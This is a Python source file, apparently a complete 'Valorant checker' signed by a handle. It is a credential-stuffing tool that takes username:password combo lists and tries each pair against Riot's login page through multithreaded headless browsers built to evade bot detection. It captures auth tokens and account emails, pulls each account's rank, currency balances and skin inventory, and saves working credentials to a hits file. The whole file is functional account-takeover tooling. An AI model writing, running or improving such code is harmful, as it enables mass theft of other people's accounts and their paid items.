import sys
import os
import json
import base64
import re
import time
import urllib3
import concurrent.futures
import requests
from datetime import datetime
from urllib.parse import urlparse, parse_qs

# Import SeleniumBase
try:
    from seleniumbase import SB
except ImportError:
    print("Please install seleniumbase: pip install seleniumbase")
    sys.exit()

# Import Rich for Professional UI
from rich.console import Console
from rich.table import Table
from rich.progress import Progress, SpinnerColumn, BarColumn, TextColumn, TimeRemainingColumn
from rich.panel import Panel
from rich.text import Text
from rich.live import Live

# Global Configuration
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
console = Console(log_path=False, log_time_format="[%X]")

# ==============================================================================
# UTILS & CONSTANTS
# ==============================================================================
class Constants:
    REGION_MAP = {
        "na": "NA (North America)",
        "eu": "EU (Europe)",
        "ap": "AP (Asia Pacific)",
        "kr": "KR (Korea)",
        "latam": "LATAM",
        "br": "BR (Brazil)"
    }
    
    RANK_MAP = {
        0: "UNRANKED", 3: "IRON 1", 4: "IRON 2", 5: "IRON 3",
        6: "BRONZE 1", 7: "BRONZE 2", 8: "BRONZE 3",
        9: "SILVER 1", 10: "SILVER 2", 11: "SILVER 3",
        12: "GOLD 1", 13: "GOLD 2", 14: "GOLD 3",
        15: "PLATINUM 1", 16: "PLATINUM 2", 17: "PLATINUM 3",
        18: "DIAMOND 1", 19: "DIAMOND 2", 20: "DIAMOND 3",
        21: "ASCENDANT 1", 22: "ASCENDANT 2", 23: "ASCENDANT 3",
        24: "IMMORTAL 1", 25: "IMMORTAL 2", 26: "IMMORTAL 3",
        27: "RADIANT"
    }

class FileManager:
    @staticmethod
    def save_hit(account_data):
        """Saves valid accounts to a file."""
        if not os.path.exists("results"):
            os.makedirs("results")
            
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        log_entry = (
            f"[{timestamp}] {account_data['username']}:{account_data['password']} | "
            f"Region: {account_data['region']} | Rank: {account_data['rank']} | "
            f"Skins: {account_data['skin_count']} | VP: {account_data['vp']} RP: {account_data['rp']}\n"
        )
        
        with open("results/hits.txt", "a", encoding="utf-8") as f:
            f.write(log_entry)

# ==============================================================================
# CORE: DATA MANAGER (DB)
# ==============================================================================
class ValorantDB:
    """Manages static game data (Skins, Buddies, Versions)."""
    def __init__(self):
        self.skins = {}
        self.levels = {}
        self.skin_tiers = {}
        self.client_version = "release-09.11-shipping-15-2989129" # Fallback
        
        # Tier Color Mapping for Rich UI
        self.TIER_COLOR_MAP = {
            "411e4a55-4e59-77b9-914a-53950ee63ce0": "yellow",  # ULTRA
            "e046854e-406c-37f4-6607-19a9ba8426fc": "red",     # EXCLUSIVE
            "60bca009-4182-7998-dee7-b8a2558dc369": "magenta", # PREMIUM
            "0cebb8be-46d7-c12a-d306-e9907bfc5a25": "green",   # DELUXE
            "12683d76-48d7-8184-2d2b-f13ea1945b0c": "blue"     # SELECT
        }
        
        self.TIER_NAME_MAP = {
            "411e4a55-4e59-77b9-914a-53950ee63ce0": "ULTRA",
            "e046854e-406c-37f4-6607-19a9ba8426fc": "EXCLUSIVE",
            "60bca009-4182-7998-dee7-b8a2558dc369": "PREMIUM",
            "0cebb8be-46d7-c12a-d306-e9907bfc5a25": "DELUXE",
            "12683d76-48d7-8184-2d2b-f13ea1945b0c": "SELECT"
        }

    def initialize(self):
        """Fetches latest version and skin database."""
        with console.status("[bold cyan]Updating Valorant Database & Version...", spinner="dots"):
            try:
                # 1. Get Version
                v_resp = requests.get("https://valorant-api.com/v1/version").json()
                self.client_version = v_resp['data']['riotClientVersion']
                console.log(f"[green]✔ Client Version Updated:[/green] {self.client_version}")

                # 2. Get Skins
                s_resp = requests.get("https://valorant-api.com/v1/weapons/skins").json()
                for item in s_resp['data']:
                    uuid = item['uuid']
                    name = item['displayName']
                    tier = item.get('contentTierUuid')
                    self.skins[uuid] = name
                    if tier: self.skin_tiers[uuid] = tier
                    
                    for level in item.get('levels', []):
                        self.levels[level['uuid']] = name
                        if tier: self.skin_tiers[level['uuid']] = tier
                
                console.log(f"[green]✔ Database Loaded:[/green] {len(self.skins)} Skins")
            except Exception as e:
                console.log(f"[red]✘ Database Update Failed:[/red] {e}")

# ==============================================================================
# CORE: AUTHENTICATION (SELENIUM)
# ==============================================================================
class RiotAuth:
    def __init__(self):
        self.access_token = None
        self.id_token = None
        self.user_email = "Hidden"

    def authenticate(self, username, password):
        """
        Uses SeleniumBase to login and capture tokens.
        Optimized for speed with explicit waits.
        """
        # Using headless mode for mass checking efficiency
        with SB(uc=True, headless=True) as sb:
            try:
                sb.open("https://support-leagueoflegends.riotgames.com/login")
                
                # Fast wait for input
                sb.wait_for_element("input[name='username']", timeout=15)
                sb.type("input[name='username']", username)
                sb.type("input[name='password']", password + "\n")
                
                # Wait for URL change indicating success or error
                start_time = time.time()
                while time.time() - start_time < 20:
                    curr_url = sb.get_current_url()
                    
                    if "multifactor" in curr_url:
                        return "2FA"
                    
                    if sb.is_element_visible(".mobile-error-text"):
                        return "INVALID"
                        
                    # Successful Login to Support Site
                    if "support-leagueoflegends.riotgames.com" in curr_url and "login" not in curr_url:
                        break
                    time.sleep(0.5)
                else:
                    return "TIMEOUT"

                # Scrape Email (Optional but useful)
                try:
                    html = sb.get_page_source()
                    emails = re.findall(r'[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}', html)
                    # Filter junk emails
                    ignore = ["riotgames", "sentry", "google", "facebook", "zendesk"]
                    for e in set(emails):
                        if not any(x in e for x in ignore):
                            self.user_email = e
                            break
                except: pass

                # Get Tokens via Authorize Endpoint
                token_url = "https://auth.riotgames.com/authorize?redirect_uri=http://localhost/redirect&client_id=riot-client&response_type=token%20id_token&nonce=1&scope=openid%20link%20ban%20lol_region%20account%20email%20phone"
                sb.open(token_url)
                
                # Capture URL params from the redirect
                end_time = time.time() + 10
                while time.time() < end_time:
                    try:
                        # CDP Command to get current URL even if page acts weird
                        target = sb.driver.execute_cdp_cmd('Target.getTargetInfo', {})
                        url = target['targetInfo']['url']
                        if "access_token" in url:
                            parsed = urlparse(url)
                            params = parse_qs(parsed.fragment)
                            self.access_token = params.get('access_token', [None])[0]
                            self.id_token = params.get('id_token', [None])[0]
                            return "SUCCESS"
                    except: pass
                    time.sleep(0.5)
                
                return "TOKEN_FAIL"

            except Exception as e:
                return f"ERROR: {str(e)}"

# ==============================================================================
# CORE: VALORANT CHECKER (API)
# ==============================================================================
class AccountChecker:
    def __init__(self, auth_data, db_instance):
        self.auth = auth_data
        self.db = db_instance
        self.session = requests.Session() # Use Session for Keep-Alive
        self.puuid = ""
        self.region = "ap"
        self.entitlements_token = ""
        self.headers = {}
        
        # Result Container
        self.data = {
            "username": "", "password": "", "region": "", 
            "level": 0, "rank": "Unranked", "peak_rank": "Unranked",
            "vp": 0, "rp": 0, "email_verified": False,
            "skins": {}, "skin_count": 0
        }

    def setup_session(self):
        """Decodes token and sets up headers."""
        try:
            # Decode ID Token
            parts = self.auth.id_token.split('.')
            payload = json.loads(base64.urlsafe_b64decode(parts[1] + "==").decode('utf-8'))
            self.puuid = payload['sub']
            
            # Determine Region
            pid = payload.get('pid', '').lower()
            tag = payload.get('r', '').lower()
            if 'na' in pid or 'us' in tag: self.region = 'na'
            elif 'eu' in pid: self.region = 'eu'
            elif 'kr' in pid: self.region = 'kr'
            else: self.region = 'ap'
            
            self.data["region"] = Constants.REGION_MAP.get(self.region, self.region.upper())

            # Get Entitlements Token
            h = {'Authorization': f'Bearer {self.auth.access_token}', 'Content-Type': 'application/json'}
            r = self.session.post('https://entitlements.auth.riotgames.com/api/token/v1', headers=h, json={})
            self.entitlements_token = r.json()['entitlements_token']
            
            # Final Headers
            self.headers = {
                'Authorization': f'Bearer {self.auth.access_token}',
                'X-Riot-Entitlements-JWT': self.entitlements_token,
                'X-Riot-ClientVersion': self.db.client_version,
                'X-Riot-ClientPlatform': "ew0KCSJwbGF0Zm9ybVR5cGUiOiAiUEMiLA0KCSJwbGF0Zm9ybU9TIjogIldpbmRvd3MiLA0KCSJwbGF0Zm9ybU9TVmVyc2lvbiI6ICIxMC4wLjE5MDQyLjEuMjU2LjY0Yml0IiwNCgkicGxhdGZvcm1DaGlwc2V0IjogIlVua25vd24iDQp9"
            }
            return True
        except: return False

    def fetch_data(self):
        """Fetches Rank, Wallet, and Inventory."""
        # 1. Rank
        try:
            r = self.session.get(f"https://pd.{self.region}.a.pvp.net/mmr/v1/players/{self.puuid}", headers=self.headers)
            if r.status_code == 200:
                data = r.json()
                tier = data.get('LatestCompetitiveUpdate', {}).get('TierAfterUpdate', 0)
                self.data['rank'] = Constants.RANK_MAP.get(tier, "UNRANKED")
        except: pass

        # 2. Wallet & Level
        try:
            r = self.session.get(f"https://pd.{self.region}.a.pvp.net/store/v1/wallet/{self.puuid}", headers=self.headers)
            if r.status_code == 200:
                bal = r.json().get('Balances', {})
                self.data['vp'] = bal.get("85ad13f7-3d1b-5128-9eb2-7cd8ee0b5741", 0)
                self.data['rp'] = bal.get("e9d24f53-8edc-4610-ae45-313723973137", 0)
                
            r_lvl = self.session.get(f"https://pd.{self.region}.a.pvp.net/account-xp/v1/players/{self.puuid}", headers=self.headers)
            if r_lvl.status_code == 200:
                self.data['level'] = r_lvl.json().get('Progress', {}).get('Level', 0)
        except: pass

        # 3. Skins (Inventory)
        try:
            r = self.session.get(f"https://pd.{self.region}.a.pvp.net/store/v1/entitlements/{self.puuid}/e7c63390-eda7-46e0-bb7a-a6abdacd2433", headers=self.headers)
            if r.status_code == 200:
                items = r.json().get('Entitlements', [])
                for item in items:
                    item_id = item['ItemID']
                    skin_name = self.db.levels.get(item_id) or self.db.skins.get(item_id)
                    
                    if skin_name and "Standard" not in skin_name and skin_name != "Melee":
                        # Determine Tier
                        tier_id = self.db.skin_tiers.get(item_id) or self.db.skin_tiers.get(self.db.levels.get(item_id, ""))
                        tier_name = self.db.TIER_NAME_MAP.get(tier_id, "STANDARD")
                        
                        if tier_name not in self.data['skins']:
                            self.data['skins'][tier_name] = []
                        if skin_name not in self.data['skins'][tier_name]:
                            self.data['skins'][tier_name].append(skin_name)
                            self.data['skin_count'] += 1
        except: pass

        return self.data

# ==============================================================================
# MAIN EXECUTION FLOW
# ==============================================================================
def process_account(line, db):
    """Worker function for threading."""
    if ":" not in line: return None
    user, password = line.strip().split(":", 1)
    
    auth = RiotAuth()
    status = auth.authenticate(user, password)
    
    if status == "SUCCESS":
        checker = AccountChecker(auth, db)
        if checker.setup_session():
            result = checker.fetch_data()
            result['username'] = user
            result['password'] = password
            FileManager.save_hit(result)
            return ("HIT", result)
    
    return (status, user)

def main():

    ascii_art = r"""
    ███╗   ██╗██╗   ██╗██╗   ██╗ █████╗ ██╗     ██╗      ██████╗ 
    ████╗  ██║██║   ██║██║   ██║██╔══██╗██║     ██║     ██╔═████╗
    ██╔██╗ ██║██║   ██║██║   ██║███████║██║     ██║     ██║██╔██║
    ██║╚██╗██║██║   ██║╚██╗ ██╔╝██╔══██║██║     ██║     ████╔╝██║
    ██║ ╚████║╚██████╔╝ ╚████╔╝ ██║  ██║███████╗███████╗╚██████╔╝
    ╚═╝  ╚═══╝ ╚═════╝   ╚═══╝  ╚═╝  ╚═╝╚══════╝╚══════╝ ╚═════╝ 
    """
    panel_content = f"              [bold cyan]{ascii_art}[/bold cyan]\n" \
                    f"              [white]VALORANT CHECKER | Coded by 0x23null[/white]"

    console.print(Panel.fit(
        panel_content,
        border_style="cyan",
        padding=(1, 2)
    ))

    # Initialize DB
    db = ValorantDB()
    db.initialize()

    # Load Combos
    combo_file = "combo.txt"
    if not os.path.exists(combo_file):
        console.print(f"[red]File '{combo_file}' not found. Please create it and add user:pass lines.[/red]")
        return

    with open(combo_file, "r", encoding="utf-8") as f:
        lines = [l.strip() for l in f.readlines() if len(l.strip()) > 5]

    console.print(f"[bold yellow]Loaded {len(lines)} accounts. Starting threads...[/bold yellow]\n")

    # Live UI Table
    table = Table(title="Live Results", show_header=True, header_style="bold white")
    table.add_column("Status", width=10)
    table.add_column("Username", width=20)
    table.add_column("Region", width=10)
    table.add_column("Rank", width=15)
    table.add_column("Skins", justify="right")
    table.add_column("VP/RP", justify="right")

    # Threading Execution
    max_threads = int(input("Enter threads: "))
    
    with Progress(
        SpinnerColumn(),
        TextColumn("[progress.description]{task.description}"),
        BarColumn(),
        TextColumn("{task.percentage:>3.0f}%"),
        TimeRemainingColumn(),
        console=console
    ) as progress:
        task_id = progress.add_task("[cyan]Checking...", total=len(lines))
        
        # Use Live Table below progress bar
        with Live(table, refresh_per_second=4, console=console):
            with concurrent.futures.ThreadPoolExecutor(max_workers=max_threads) as executor:
                # Submit tasks
                futures = {executor.submit(process_account, line, db): line for line in lines}
                
                for future in concurrent.futures.as_completed(futures):
                    status, data = future.result()
                    
                    if status == "HIT":
                        # Format Skins
                        skin_str = f"[bold green]{data['skin_count']}[/bold green]"
                        # Format Rank color
                        rank_color = "white"
                        if "Ascendant" in data['rank'] or "Immortal" in data['rank']: rank_color = "red"
                        
                        table.add_row(
                            "[green]HIT[/green]", 
                            data['username'], 
                            data['region'], 
                            f"[{rank_color}]{data['rank']}[/{rank_color}]", 
                            skin_str,
                            f"{data['vp']} / {data['rp']}"
                        )
                    elif status == "2FA":
                        table.add_row("[yellow]2FA[/yellow]", str(data), "-", "-", "-", "-")
                    elif status == "INVALID":
                        pass # Don't spam table with bad logins
                    
                    progress.advance(task_id)

    console.print("\n[bold green]Check Completed! Valid accounts saved to 'results/hits.txt'[/bold green]")

if __name__ == "__main__":
    main()